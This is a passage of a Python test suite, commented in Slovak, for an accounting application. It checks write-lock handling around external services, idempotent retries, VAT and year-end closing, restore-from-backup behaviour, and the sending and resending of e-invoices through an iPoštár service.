    # prvá platba vyššia ako faktúra: vidno ju hneď, bez otázky
    C.post(u + "/documents", json={"kind": "FP", "partner_id": p, "ext_number": "78", "date_issue": "2026-12-01", "lines": [{"account": "518", "base": 200}], "post": True})
    assert "id" in out(250, ref="78")


def test_cc7_cc9_outside_calls_do_not_hold_the_write_lock(monkeypatch):
    """VIES, skúšobný e-mail, kurzy, čítanie dokladu, iPoštár, Odoo a ručná záloha bežia mimo zámku zápisov. Kým služba odpovedá,
    kolega ukladá ďalej; pred dvojitým odoslaním faktúry chráni riadok SENDING."""
    import threading
    from app import db, registers, mailer, fx, odoo, backup, intake, ipostar as ip
    held, now = [], lambda what: held.append((what, db.write_lock.locked()))
    srv = _Postar(); monkeypatch.setattr(ip, "request", lambda *a, **k: (now("ipostar"), srv(*a, **k))[1])
    c, u, fv = _postar_firm("Mimo zámku CC7 s. r. o.")
    try:
        assert C.put(u + "/ipostar", json={"api_key": srv.KEY}).status_code == 200
        # VIES: výsledok sa neuloží k IČ DPH, ktoré medzitým niekto zmenil
        p = C.post(u + "/partners", json={"name": "Partner CC7", "ic_dph": "SK2020999999"}).json(); pu = u + f"/partners/{p['id']}"
        ok = {"valid": True, "vat": "x", "checked": "2026-12-24", "name": "N", "error": None}
        monkeypatch.setattr(registers, "vies", lambda vat: (now("vies"), ok)[1])
        assert C.post(pu + "/vies").json()["partner"]["vies_valid"] == 1
        def change(vat):
            now("vies"); t = threading.Thread(target=lambda: C.patch(pu, json={"ic_dph": "SK2020888888"})); t.start(); t.join(10); assert not t.is_alive()      # kolega uloží, kým služba odpovedá
            return ok
        monkeypatch.setattr(registers, "vies", change); r = C.post(pu + "/vies"); assert r.status_code == 200 and r.json()["partner"]["ic_dph"] == "SK2020888888" and r.json()["partner"]["vies_valid"] is None
        monkeypatch.setattr(mailer, "send_now", lambda *a, **k: now("mail")); assert C.post("/api/v1/mail/test", json={"to": "a@b.example.sk"}).status_code == 200
        real = backup.make; monkeypatch.setattr(backup, "make", lambda *a, **k: (now("backup"), {"name": "x", "size": 1})[1]); assert C.post("/api/v1/backups").status_code == 200; monkeypatch.setattr(backup, "make", real)
        # kurz ECB pri zápise: stiahne sa pred zámkom, zápis ho nájde; nedostupná služba sa neskúša pri každom riadku znova
        class R:
            def __init__(self, cur): self.cur = cur
            def __enter__(self): return self
            def __exit__(self, *a): return False
            def read(self): return f"CURRENCY,TIME_PERIOD,OBS_VALUE\n{self.cur},2026-03-02,2.0\n{self.cur},2026-03-03,4.0\n".encode()
        def ecb(req, timeout=10):
            now("ecb"); cur = req.full_url.split("/D.")[1][:3]
            if cur == "TRY": raise OSError("nedostupné")
            return R(cur)
        monkeypatch.setattr(fx.urllib.request, "urlopen", ecb)
        d = C.post(u + "/invoices", json={"kind": "FV", "partner_id": p["id"], "currency": "NOK", "date_issue": "2026-03-04", "date_tax": "2026-03-04", "post": True, "lines": [{"text": "x", "qty": 1, "price": 100, "vat_code": "V23"}]}); assert d.status_code == 200, d.text
        assert C.post(u + "/entries", json={"date": "2026-03-03", "md": "518", "d": "321", "currency": "DKK", "fc_amount": 100, "partner_id": p["id"], "ref": "9"}).json()["amount"] == 50
        assert C.post(u + "/documents", json={"kind": "FP", "partner_id": p["id"], "currency": "HUF", "ext_number": "H1", "date_issue": "2026-03-04", "lines": [{"account": "518", "base": 100}]}).status_code == 200
        n = len(held); r = C.post(u + "/entries", json={"date": "2026-03-03", "md": "518", "d": "321", "currency": "TRY", "fc_amount": 100, "partner_id": p["id"]}); assert r.status_code == 400 and "Kurz TRY" in r.json()["detail"] and len(held) == n + 1
        # iPoštár: stav, prevzatie, odoslanie
        inv = fv(); iu = u + f"/documents/{inv['id']}"; go, wait = threading.Event(), threading.Event(); res = {}
        def slow(method, path, params, data):
            if method == "POST": wait.set(); assert go.wait(20)
        srv.hook = slow
        t = threading.Thread(target=lambda: res.update(a=C.post(iu + "/ipostar", json={}))); t.start(); assert wait.wait(10)
        # kým služba odpovedá: druhé odoslanie sa odmietne, faktúra je zamknutá, ostatné zápisy idú
        r = C.post(iu + "/ipostar", json={}); assert r.status_code == 409 and "práve odosiela" in r.json()["detail"], r.text
        assert C.post(iu + "/ipostar/status").status_code == 409 and C.post(iu + "/unpost").status_code == 409 and C.patch(pu, json={"note": "uloží sa"}).status_code == 200
        assert C.get(iu).json()["ipostar"]["sent"]["status"] == "SENDING"; go.set(); t.join(20); srv.hook = None
        assert res["a"].status_code == 200 and len(srv.posts) == 1 and C.get(iu).json()["ipostar"]["sent"]["remote_id"] == "7000" and C.post(iu + "/ipostar", json={}).status_code == 409
        assert C.post(iu + "/ipostar/status").json()["sent"]["status"] == "SENT"
        # faktúra zmenená počas overovania príjemcu neodíde; odmietnutie službou obsadenie zruší; po páde programu sa dá odoslať znova
        inv = fv(); iu = u + f"/documents/{inv['id']}"; rev = next(e for e in inv["entries"] if e["d"] == "602")
        def meddle(method, path, params, data):
            if path.startswith("/participants/"):
                t = threading.Thread(target=lambda: C.patch(u + f"/entries/{rev['id']}", json={"d": "604"})); t.start(); t.join(10); assert not t.is_alive()
        srv.hook = meddle; r = C.post(iu + "/ipostar", json={}); srv.hook = None; assert r.status_code == 409 and "zmenila" in r.json()["detail"] and len(srv.posts) == 1
        srv.hook = lambda m, *a: srv.j(402, {}) if m == "POST" else None; assert C.post(iu + "/ipostar", json={}).status_code == 400; srv.hook = None
        assert C.get(iu).json()["ipostar"]["sent"] is None and C.get(iu).json()["ipostar"].get("locked") is None
        db.insert("ipostar_sent", {"company_id": c, "doc_id": inv["id"], "status": "SENDING", "sandbox": 0, "sent_at": "2026-12-01T10:00:00", "sent_by": "x"}); db.commit()
        x = C.get(iu).json()["ipostar"]; assert x["sent"]["status"] == "FAILED" and "prerušilo" in x["sent"]["error"] and x["locked"] is True
        assert C.post(iu + "/ipostar", json={}).status_code == 200 and C.get(iu).json()["ipostar"]["sent"]["remote_id"] == "7001"
        # Odoo a čítanie dokladu
        monkeypatch.setattr(odoo, "call", lambda *a, **k: (now("odoo"), [])[1]); r = C.put(u + "/odoo", json={"url": "https://odoo.test", "db": "x", "api_key": "k"}); assert r.status_code == 200, r.text
        db.run("UPDATE odoo_links SET odoo_company_id=1 WHERE company_id=?", (c,)); db.commit(); assert C.post(u + "/odoo/pull").json()["imported"] == []
        phase = intake.phase_read; monkeypatch.setattr(intake, "phase_read", lambda *a, **k: (now("read"), phase(*a, **k))[1])
        f = C.post(u + "/inbox?filename=sken.pdf", content=b"%PDF-1.4\n%%EOF").json(); r = C.post(u + f"/documents/{f['id']}/read?wait=1"); assert r.status_code == 200, r.text
        assert {w for w, _ in held} == {"vies", "mail", "backup", "ecb", "ipostar", "odoo", "read"} and not any(x for _, x in held), held
        assert not db.write_lock.locked()
    finally:
        monkeypatch.undo(); fx._asked.clear(); _postar_clean()


def test_cc8_repeated_save_after_a_lost_answer_and_busy_server(monkeypatch):
    """to isté stlačenie poslané znova (X-Req-Id) dostane prvú odpoveď a nič sa nezapíše druhý raz, pri každej ceste firmy; kto sa nedočká
    zámku zápisov, dostane jasné 503 a nič sa nezapíše."""
    import asyncio
    from app import db, main as m
    c = C.post("/api/v1/companies", json={"name": "Stratená odpoveď CC8", "year": 2026}, headers={"x-req-id": "f1"}).json()["id"]; u = f"/api/v1/c/{c}"
    assert C.post("/api/v1/companies", json={"name": "Stratená odpoveď CC8", "year": 2026}, headers={"x-req-id": "f1"}).json()["id"] == c
    H = lambda k: {"x-req-id": k}; n = lambda t: db.one(f"SELECT count(*) AS n FROM {t} WHERE company_id=?", (c,))["n"]
    for path, table, body in (("/partners", "partners", {"name": "Raz"}), ("/assets", "assets", {"name": "Stroj", "account": "022", "date_in": "2026-01-01", "cost": 5000, "acc_months": 48, "tax_group": 2}),
                              ("/schedules", "schedules", {"kind": "op_lease", "name": "Nájom", "params": {"monthly": 100, "n": 6, "first_due": "2026-12-01"}}), ("/vehicles", "vehicles", {"plate": "BA111AA"}),
                              ("/trips", "trips", {"person": "Ján", "start": "2026-12-01T08:00", "end": "2026-12-01T18:00", "place": "Nitra", "purpose": "x"}),
                              ("/dividends", "documents", {"profit_year": 2025, "decided": "2026-06-30", "paid": "2026-07-10", "recipients": [{"name": "Raz", "kind": "fo", "amount": 100}]})):
        b0 = n(table); a = C.post(u + path, json=body, headers=H(path)); assert a.status_code == 200, (path, a.text)
        b = C.post(u + path, json=body, headers=H(path)); assert b.status_code == 200 and b.json() == a.json() and b.headers["x-repeated"] == "1" and n(table) == b0 + 1, path
    p = db.one("SELECT id, ver FROM partners WHERE company_id=? AND name='Raz'", (c,)); pu = u + f"/partners/{p['id']}"
    # zmena s počítadlom: zopakovanie po stratenej odpovedi nie je konflikt so sebou samým
    h = {**H("zmena"), "x-ver": str(p["ver"])}; a = C.patch(pu, json={"note": "a"}, headers=h); b = C.patch(pu, json={"note": "a"}, headers=h); assert a.json() == b.json() and b.status_code == 200
    assert C.patch(pu, json={"note": "b"}, headers={**H("iny"), "x-ver": str(p["ver"])}).status_code == 409
    # chyba ani otázka sa neodkladá; kľúč inej cesty alebo iného používateľa nič nevydá
    assert C.post(u + "/partners", json={}, headers=H("chyba")).status_code == 400 and "id" in C.post(u + "/partners", json={"name": "Dva"}, headers=H("chyba")).json()
    assert "x-repeated" not in C.post(u + "/partners", json={"name": "Tri"}, headers=H("/vehicles")).headers
    x = {"kind": "FP", "partner_id": p["id"], "ext_number": "5", "date_issue": "2026-12-01", "lines": [{"account": "518", "base": 10}]}; C.post(u + "/documents", json=x)
    assert "needs_confirm" in C.post(u + "/documents", json=x, headers=H("otazka")).json() and "id" in C.post(u + "/documents", json={**x, "force": True}, headers=H("otazka")).json()
    try:
        admin, s = _with_users({"accountant": c}); assert "x-repeated" not in s["accountant"].post(u + "/partners", json={"name": "Raz"}, headers=H("/partners")).headers
        assert client().post(u + "/partners", json={"name": "Raz"}, headers=H("/partners")).status_code == 401
    finally:
        _no_users()
    # obsadený zámok zápisov
    monkeypatch.setattr(m, "LOCK_WAIT", 0.2)
    assert db.write_lock._locked is False; db.write_lock._locked = True
    try:
        r = C.post(u + "/partners", json={"name": "Neuloží sa"}); assert r.status_code == 503 and "nič sa neuložilo" in r.json()["detail"] and C.get(u + "/lookups").status_code == 200
    finally:
        db.write_lock._locked = False
    assert C.post(u + "/partners", json={"name": "Uloží sa"}).status_code == 200 and not db.one("SELECT 1 AS x FROM partners WHERE company_id=? AND name='Neuloží sa'", (c,))


def test_cc10_cc6_one_request_is_one_transaction_and_no_import_on_the_event_loop(monkeypatch):
    """chyba uprostred uzávierky roka alebo importu nenechá nič napoly. žiadna obsluha nebeží na slučke udalostí."""
    import inspect
    from fastapi.routing import APIRoute
    from app import db, ledger, main as m
    assert [r.path for r in app.routes if isinstance(r, APIRoute) and inspect.iscoroutinefunction(r.endpoint)] == []
    c = C.post("/api/v1/companies", json={"name": "Uzávierka CC10", "year": 2026}).json()["id"]; u = f"/api/v1/c/{c}"
    assert C.post(u + "/entries", json={"date": "2026-12-01", "md": "221", "d": "602", "amount": 100}).status_code == 200
    state = lambda: tuple(db.one(f"SELECT count(*) AS n FROM {t} WHERE company_id=?", (c,))["n"] for t in ("documents", "entries", "accounts")) + (db.one("SELECT locked_until FROM companies WHERE id=?", (c,))["locked_until"],)
    before, real = state(), ledger.create_document
    def boom(cid, d, actor="user"):
        if d.get("kind") == "PS": raise ValueError("prerušené po uzávierkovom doklade")
        return real(cid, d, actor)
    monkeypatch.setattr(ledger, "create_document", boom)
    r = C.post(u + "/year-close?year=2026"); assert r.status_code == 400 and "prerušené" in r.json()["detail"] and state() == before and not C.get(u + "/year-close?year=2026").json()["closed"]
    monkeypatch.undo(); r = C.post(u + "/year-close?year=2026"); assert r.status_code == 200 and C.get(u + "/year-close?year=2026").json()["closed"] and state()[3] == "2026-12-31"


def test_cc11_vat_close_compares_with_what_was_shown_and_downloaded():
    """medzi zobrazením (alebo stiahnutím XML) priznania a uzavretím obdobia pribudol doklad kolegu: uzavretie sa opýta, bez údaja z obrazovky ide ako doteraz."""
    c = C.post("/api/v1/companies", json={"name": "Uzavretie CC11", "year": 2026, "vat_payer": 1, "vat_period": "M", "dic": "2020111222", "ic_dph": "SK2020111222"}).json()["id"]; u = f"/api/v1/c/{c}"
    p = C.post(u + "/partners", json={"name": "Odberateľ", "ic_dph": "SK2020123456"}).json()["id"]
    fv = lambda n, base: C.post(u + "/documents", json={"kind": "FV", "partner_id": p, "ext_number": n, "vs": n, "date_issue": "2026-10-05", "lines": [{"account": "602", "base": base, "vat_code": "V23"}], "post": True}).json()
    assert fv("1", 1000)["status"] == "posted"
    seen = C.get(u + "/vat/2026-10").json()["seen"]; assert seen["result"] == 230 and C.get(u + "/vat/2026-10").json()["seen"]["state"] == seen["state"]
    d = fv("2", 100)
    q = C.post(u + "/vat/2026-10/close", json={"seen": seen}).json()["needs_confirm"]; assert "230.00 -> 253.00" in q and d["number"] in q and "XML" not in q
    assert not C.get(u + "/vat/2026-10").json()["lock"]["closed"]
    # XML stiahnuté, potom ďalší doklad; obrazovka je čerstvá, podané je však staré XML
    assert C.get(u + "/vat/2026-10/dph.xml").status_code == 200; d = fv("3", 100); seen = C.get(u + "/vat/2026-10").json()["seen"]
    q = C.post(u + "/vat/2026-10/close", json={"seen": seen}).json()["needs_confirm"]; assert "XML priznania stiahnuté" in q and "253.00, teraz 276.00" in q and "Od zobrazenia" not in q
    assert C.get(u + "/vat/2026-10/dph.xml").status_code == 200
    r = C.post(u + "/vat/2026-10/close", json={"seen": seen}).json(); assert r["closed"] and r["filed_result"] == 276
    fv("4", 100); assert C.post(u + "/vat/2026-11/close").json()["closed"]          # bez údaja z obrazovky ako doteraz


def test_cc14_restore_stops_old_screens_and_ends_sessions(monkeypatch):
    """po obnove zo zálohy zápis zo starej obrazovky (iná značka obnovy) skončí 409, rozbehnutá požiadavka nič nezapíše a každý sa prihlási znova."""
    import threading
    from app import db, registers
    c = C.post("/api/v1/companies", json={"name": "Obnova CC14", "year": 2026}).json()["id"]; u = f"/api/v1/c/{c}"
    p = C.post(u + "/partners", json={"name": "Partner", "ic_dph": "SK2020123456"}).json()["id"]
    try:
        admin, s = _with_users({"accountant": c}); b = s["accountant"]
        name = admin.post("/api/v1/backups").json()["name"]; mark = b.get(u + "/lookups").headers["x-restored"]
        assert b.patch(u + f"/partners/{p}", json={"note": "a"}, headers={"x-restored": mark}).status_code == 200
        # overenie vo VIES beží, medzitým sa program obnoví: výsledok sa nezapíše
        def vies(vat):
            t = threading.Thread(target=lambda: admin.post(f"/api/v1/backups/{name}/restore", json={"confirm": name})); t.start(); t.join(30); assert not t.is_alive()
            return {"valid": True, "vat": vat, "checked": "x", "name": "y", "error": None}
        monkeypatch.setattr(registers, "vies", vies)
        r = b.post(u + f"/partners/{p}/vies"); assert r.status_code == 400 and "obnovený zo zálohy" in r.json()["detail"], r.text
        assert b.get(u + "/lookups").status_code == 401 and admin.get("/api/v1/users").status_code == 401
        assert b.post("/api/v1/login", json={"login": "u-accountant", "password": "heslo-dlhe-123"}).status_code == 200
        now = b.get(u + "/lookups"); assert now.headers["x-restored"] != mark and now.json()["partners"][0]["note"] is None and now.json()["partners"][0]["vies_valid"] is None
        r = b.patch(u + f"/partners/{p}", json={"note": "zo starej obrazovky"}, headers={"x-restored": mark}); assert r.status_code == 409 and "obnovený zo zálohy" in r.json()["detail"]
        assert b.patch(u + f"/partners/{p}", json={"note": "nová"}, headers={"x-restored": now.headers["x-restored"]}).status_code == 200
        assert b.patch(u + f"/partners/{p}", json={"note": "bez značky"}).status_code == 200
        db._mark = None; assert db.restore_mark() == now.headers["x-restored"]          # platí aj po reštarte
    finally:
        monkeypatch.undo(); _no_users()


def _calendar(monkeypatch, *day):
    """Program si myslí, že dnes je day (rok, mesiac, deň)."""
    import datetime
    real = datetime.date

    class Day(real):
        @classmethod
        def today(cls):
            return cls(*day)
    monkeypatch.setattr(datetime, "date", Day)


def test_last_client_follows_the_calendar_year(monkeypatch):
    """Klient má bežný kalendárny rok sám od seba; kancelária, kľúče API a režim jedného používateľa sa nemenia.
    V januári mu ostanú neuhradené faktúry a výsledok minulého roka, faktúra dostane číslo z nového radu."""
    from app import db
    c, u, fv = _postar_firm("Klient v januári s. r. o."); later = C.post("/api/v1/companies", json={"name": "Od roku 2027 s. r. o.", "year": 2027, "dic": "2020111333"}).json()["id"]
    paid, owed = fv(), fv(lines=[{"text": "Neuhradená", "qty": 1, "price": 200, "vat_code": "V23", "account": "602"}])
    C.post(u + "/entries", json={"date": "2026-12-20", "md": "221", "d": "311", "amount": 123, "text": "úhrada", "partner_id": paid["partner_id"], "ref": paid["vs"]})
    fp = C.post(u + "/documents", json={"kind": "FP", "partner": "Dodávateľ s. r. o.", "ext_number": "D-1", "vs": "991", "date_issue": "2026-12-05", "date_tax": "2026-12-05", "post": True, "lines": [{"account": "518", "base": 50}]}).json()
    key = C.post("/api/v1/api-keys", json={"name": "k", "role": "full", "company_id": c}).json()["key"]
    try:
        admin, s = _with_users({"owner": c, "staff": c, "accountant": c, "readonly": c})
        uid = next(x["id"] for x in admin.get("/api/v1/users").json() if x["login"] == "u-owner"); admin.put(f"/api/v1/users/{uid}/companies/{later}", json={"role": "owner"})
        yr = lambda who, cu=u, **h: who.get(cu + "/lookups", headers=h).json()["company"]["year"]
        ids = lambda who, q="": {d["id"] for d in who.get(u + "/documents" + q).json()}
        _calendar(monkeypatch, 2026, 12, 31)
        assert yr(s["owner"]) == yr(s["accountant"]) == 2026 and yr(s["owner"], f"/api/v1/c/{later}") == 2027       # prvý rok firmy je až budúci
        o = s["owner"].get(u + "/client/summary").json()
        assert o["year"] == 2026 and o["result"] == 250 and o["last_year"] is None and not o["empty"] and ids(s["owner"]) == {paid["id"], owed["id"], fp["id"]}
        # odhad dane klient vidí až po uvoľnení účtovníkom
        assert o["tax"] is None and not o["released"] and s["accountant"].put(u + "/client-report", json={"released": True}).status_code == 200
        o = s["owner"].get(u + "/client/summary").json(); assert o["released"] and o["tax"]["estimate"] > 0
        _calendar(monkeypatch, 2027, 1, 2)
        assert yr(s["owner"]) == yr(s["staff"]) == yr(s["readonly"]) == 2027 and yr(s["owner"], **{"x-year": "2026"}) == 2027 and yr(s["owner"], f"/api/v1/c/{later}") == 2027
        assert yr(admin) == yr(s["accountant"]) == yr(TestClient(app), **{"x-api-key": key}) == 2026 and db.one("SELECT year FROM companies WHERE id=?", (c,))["year"] == 2026
        assert {x["id"]: x["year"] for x in s["owner"].get("/api/v1/overview").json()}[c] == 2027 and {x["id"]: x["year"] for x in s["accountant"].get("/api/v1/overview").json()}[c] == 2026
        assert s["readonly"].put(u + "/my-year", json={"year": 2026}).status_code == 200 and yr(s["readonly"]) == 2026
        # nový rok je prázdny, ale zostatky, neuhradené faktúry a výsledok minulého roka ostávajú
        n = s["owner"].get(u + "/client/summary").json()
        assert n["empty"] and n["year"] == 2027 and n["as_of"] == "2027-01-02" and n["result"] == 0 and n["tax"] is None and n["bank"] == o["bank"] == 123
        assert (n["receivables"]["total"], n["payables"]["total"]) == (o["receivables"]["total"], o["payables"]["total"]) == (246, 50) and n["receivables"]["top"][0]["ref"] == owed["vs"]
        assert n["last_year"]["year"] == 2026 and n["last_year"]["result"] == 250 and n["last_year"]["tax"] == o["tax"]["estimate"]
        pay = s["owner"].get(u + "/client/payments").json(); assert [x["amount"] for x in pay["payables"]] == [50] and [x["amount"] for x in pay["receivables"]] == [246]
        assert ids(s["owner"]) == ids(s["staff"]) == {owed["id"], fp["id"]} and ids(s["owner"], "?all=1") == {paid["id"], owed["id"], fp["id"]} < ids(s["accountant"])
        # faktúra vystavená 2. 1. 2027: rad 2027, bez otázky na rok; faktúra ešte za december ide tiež
        k = fv(cl=s["owner"], date_issue="2027-01-02", date_tax="2027-01-02")
        assert k["ext_number"].startswith("2027") and k["ext_number"].endswith("0001") and k["status"] == "proposed" and k["id"] in ids(s["owner"]), k["ext_number"]
        assert fv(cl=s["owner"], date_issue="2026-12-31", date_tax="2026-12-31")["ext_number"].startswith("2026")
        assert s["owner"].post(u + "/invoices", json={"kind": "FV", "partner_id": owed["partner_id"], "date_issue": "2031-01-02", "date_tax": "2031-01-02", "lines": [{"text": "x", "qty": 1, "price": 1}]}).status_code == 400
        n = s["owner"].get(u + "/client/summary").json(); assert not n["empty"] and n["revenue"] == 100 and n["last_year"]["year"] == 2026
        from app import auth
        assert auth.years_open(db.one("SELECT * FROM companies WHERE id=?", (c,)), 2026) == (2026, 2027)
        # uzavretý minulý rok sa už neukazuje zvlášť
        db.run("INSERT INTO documents(company_id, kind, number, status, date_issue, date_tax, source) VALUES (?,'UZ','UZ1','posted','2026-12-31','2026-12-31','uzavierka')", (c,)); db.commit()
        assert s["owner"].get(u + "/client/summary").json()["last_year"] is None
    finally:
        monkeypatch.undo(); _no_users(); _postar_clean()


def test_last_client_sends_and_accountant_marks_as_sent_by_hand(monkeypatch):
    """Zoznam klienta nesie stav u poštára bez mien účtovníkov; po stratenej odpovedi účtovník (len plná rola) označí
    faktúru ako odoslanú ručne, s dôvodom a v histórii, a označenie vie zrušiť; označená je zamknutá a znova sa neposiela."""
    from app import ipostar as ip, db
    srv = _Postar(); monkeypatch.setattr(ip, "request", srv)
    c, u, fv = _postar_firm("Ručné označenie s. r. o.")
    try:
        assert C.put(u + "/ipostar", json={"api_key": srv.KEY}).status_code == 200
        admin, s = _with_users({"owner": c, "staff": c, "junior": c, "accountant": c, "readonly": c}); acc, own = s["accountant"], s["owner"]
        row = lambda who, i: next(d for d in who.get(u + "/documents?all=1").json() if d["id"] == i)["ipostar"]
        # klient: vystavená neschválená faktúra sa dá poslať, návrh nie; v zozname vidno stav, cudzie meno nie
        k, n, e = fv(cl=own), fv(cl=own, post=False), fv(cl=acc); pu = lambda d, x="": u + f"/documents/{d['id']}/ipostar{x}"
        assert row(own, k["id"]) == {"on": True, "sent": None} and row(own, n["id"])["draft"] is True and row(s["staff"], e["id"]) == {"on": True, "sent": None}
        r = own.post(pu(k), json={}).json(); assert r["sent"]["status"] == "QUEUED" and "remote_id" not in r["sent"]
        assert row(own, k["id"])["locked"] and row(own, k["id"])["sent"]["sent_by"] == "owner" and row(s["staff"], k["id"])["sent"]["sent_by"] is None
        assert acc.post(pu(e), json={}).status_code == 200 and row(own, e["id"])["sent"]["sent_by"] is None and "accountant" not in own.get(u + f"/documents/{e['id']}").text
        # ručne sa neoznačí faktúra, ktorá sa ešte neposielala, ani odoslaná
        f = fv(cl=acc); why = {"reason": "je v zákazníckej zóne", "remote_id": "8123"}
        assert acc.post(pu(f, "/manual"), json=why).status_code == 409 and acc.post(pu(e, "/manual"), json=why).status_code == 409 and acc.post(pu(n, "/manual"), json=why).status_code == 400
        def lost(method, path, params, data):
            if method == "POST":
                raise ip.PostarError("iPoštár je nedostupný: timed out", None, ip.NO_ANSWER)
        srv.hook = lost
        assert acc.post(pu(f), json={}).status_code == 502; srv.hook = None
        st = lambda who=acc: who.get(u + f"/documents/{f['id']}").json()["ipostar"]
        assert st()["unclear"] is True and st()["sent"] is None and "unclear" not in st(own)
        for who in ("owner", "staff", "junior", "readonly"):
            assert s[who].post(pu(f, "/manual"), json=why).status_code == 403 and s[who].delete(pu(f, "/manual")).status_code == 403
        assert acc.post(pu(f, "/manual"), json={"reason": " "}).status_code == 400
        r = acc.post(pu(f, "/manual"), json=why).json()["sent"]
        assert (r["status"], r["status_text"], r["final"], r["remote_id"], r["note"], r["sent_by"]) == ("MANUAL", "odoslaná - označené ručne", True, "8123", why["reason"], "accountant")
        # platí ako odoslaná: zamknutá, znova sa neposiela, stav sa u služby nezisťuje; klient vidí, že ide o ručné označenie, nie dôvod
        n0 = len(srv.posts)
        assert st()["locked"] and acc.post(pu(f), json={}).status_code == own.post(pu(f), json={}).status_code == acc.post(pu(f, "/status")).status_code == 409 and len(srv.posts) == n0
        assert acc.post(u + f"/documents/{f['id']}/unpost").status_code == 409 and acc.delete(u + f"/documents/{f['id']}").status_code >= 400
        assert row(own, f["id"])["sent"]["status"] == "MANUAL" and why["reason"] not in own.get(u + "/documents?all=1").text and "8123" not in own.get(u + "/documents?all=1").text
        log = lambda act: json.loads(db.one("SELECT detail FROM audit WHERE action=? AND obj_id=? ORDER BY id DESC LIMIT 1", (act, f["id"]))["detail"])
        assert log("mark-sent")["reason"] == why["reason"] and log("mark-sent")["remote_id"] == "8123"
        # zrušenie označenia: znova neodoslaná, dá sa poslať aj znova označiť; skutočná zásielka sa takto nezruší
        assert acc.delete(pu(e, "/manual")).status_code == 409
        r = admin.delete(pu(f, "/manual")).json(); assert r["sent"] is None and log("unmark-sent")["marked_by"] == "accountant" and log("unmark-sent")["reason"] == why["reason"]
        assert "locked" not in st() and st()["unclear"] is True and acc.delete(pu(f, "/manual")).status_code == 409
        assert acc.post(pu(f), json={}).json()["sent"]["status"] == "QUEUED" and len(srv.posts) == n0 + 1
        # program počas odosielania spadol: aj vtedy sa dá označiť
        g = fv(cl=acc); db.insert("ipostar_sent", {"company_id": c, "doc_id": g["id"], "status": "SENDING", "sandbox": 0, "sent_at": "2026-12-01T10:00:00", "sent_by": "x"}); db.commit()
        assert acc.get(u + f"/documents/{g['id']}").json()["ipostar"]["unclear"] and acc.post(pu(g, "/manual"), json=why).json()["sent"]["status"] == "MANUAL"
    finally:
        _no_users(); _postar_clean()


def test_last_rejected_invoice_may_be_changed_and_sent_again(monkeypatch):
    """Faktúra odmietnutá príjemcom sa smie meniť ako neodoslaná (tie isté roly); platiteľa DPH sa program raz
    opýta (§ 85o ods. 5 zákona o DPH), neplatiteľa nie. Opravená ide znova s novým kľúčom, nezmenená nie. Odoslaná a neodmietnutá ostáva zamknutá."""
    from app import ipostar as ip, db
    srv = _Postar(); monkeypatch.setattr(ip, "request", srv); ans = {}
    def hook(method, path, params, data):
        if method == "GET" and path.startswith("/invoices/"):
            return srv.j(200, {"status": "SENT", "error": None, "mls_status": None, **ans})
        if method == "POST":
            srv.sent.clear()            # služba po odmietnutí prijme to isté číslo znova (predpoklad, otázka na iPoštár)
    srv.hook = hook; go = {"X-Go-On": "1"}
    for payer in (1, 0):
        _postar_clean(); ans.clear(); code = "V23" if payer else None
        c, u, fv = _postar_firm(f"Odmietnutá {payer} s. r. o.", vat_payer=payer); C.put(u + "/ipostar", json={"api_key": srv.KEY})
        L = lambda price: [{"text": "Služba", "qty": 1, "unit": "ks", "price": price, "vat_code": code, "account": "602"}]
        a, b = fv(lines=L(100)), fv(lines=L(100)); du = lambda d, x="": u + f"/documents/{d['id']}{x}"
        st = lambda d: C.post(du(d, "/ipostar/status")).json()["sent"]
        for d in (a, b): assert C.post(du(d, "/ipostar"), json={}).status_code == 200 and st(d)["final"] is False      # odmietnutie môže ešte prísť
        ans.update(mls_status="AP"); assert st(b)["status"] == "SENT" and st(b)["final"] is True
        ans.update(mls_status="RE", mls_reason="Chýba číslo objednávky"); r = st(a)
        assert (r["status"], r["status_text"], r["error"], r["final"]) == ("REJECTED", "odmietnutá príjemcom", "Chýba číslo objednávky", True)
        # odoslaná a neodmietnutá: zamknutá ako doteraz, potvrdenie nepomôže
        assert C.post(du(b, "/unpost"), headers=go).status_code == 409 and "ask" not in C.post(du(b, "/unpost")).json() and C.get(du(b)).json()["ipostar"]["locked"]
        assert "locked" not in C.get(du(a)).json()["ipostar"]
        # nezmenená sa znova nepošle
        n0 = len(srv.posts); r = C.post(du(a, "/ipostar"), json={}); assert r.status_code == 409 and "nezmenila" in r.json()["detail"] and len(srv.posts) == n0
        # zmena samotného účtu sa nepýta nikdy, ostatné len platiteľa a len raz
        rev = next(x for x in a["entries"] if x["d"].startswith("602")); assert C.patch(u + f"/entries/{rev['id']}", json={"d": "604"}).status_code == 200
        if payer:
            for r in (C.post(du(a, "/unpost")), C.patch(u + f"/entries/{rev['id']}", json={"text": "iné"})):
                assert r.status_code == 409 and "§ 85o ods. 5" in r.json()["ask"] and "Chceš napriek tomu" in r.json()["ask"]
            assert C.get(du(a)).json()["status"] == "posted"
            assert C.post(du(a, "/unpost"), headers=go).json()["status"] == "proposed"
        else:
            assert C.post(du(a, "/unpost")).json()["status"] == "proposed"
        assert C.post(du(a, "/ipostar"), json={}).status_code == 400            # návrh sa neposiela
        r = C.put(u + f"/invoices/{a['id']}", json={"kind": "FV", "partner_id": a["partner_id"], "date_issue": "2026-12-10", "date_tax": "2026-12-10", "post": True, "lines": L(90)})
        assert r.status_code == 200 and r.json()["number"] == a["number"] and r.json()["total"] == (110.7 if payer else 90) and r.json()["ipostar"]["sent"]["status"] == "REJECTED", r.text
        ans.clear(); r = C.post(du(a, "/ipostar"), json={}); assert r.status_code == 200 and r.json()["sent"]["status"] == "QUEUED", r.text
        keys = [x[3]["Idempotency-Key"] for x in srv.posts if f"-{a['id']}-" in x[3]["Idempotency-Key"]]; assert len(keys) == len(set(keys)) == 2
        log = [(x["action"], json.loads(x["detail"])) for x in db.q("SELECT action, detail FROM audit WHERE obj='document' AND obj_id=? AND action IN ('send', 'rejected') ORDER BY id", (a["id"],))]
        assert [x[0] for x in log] == ["send", "rejected", "send"] and log[1][1]["reason"] == "Chýba číslo objednávky" and log[2][1]["after_rejected"] == str(log[0][1]["remote_id"])
        assert C.post(du(a, "/unpost"), headers=go).status_code == 409 and C.get(du(a)).json()["ipostar"]["locked"]        # znova odoslaná = znova zamknutá
        # ručne označená je zamknutá ako odoslaná, nie ako odmietnutá
        db.run("UPDATE ipostar_sent SET status='MANUAL' WHERE doc_id=?", (a["id"],)); db.commit(); assert C.post(du(a, "/unpost"), headers=go).status_code == 409
    # roly: odmietnutú mení len ten, kto smie meniť vystavenú neodoslanú
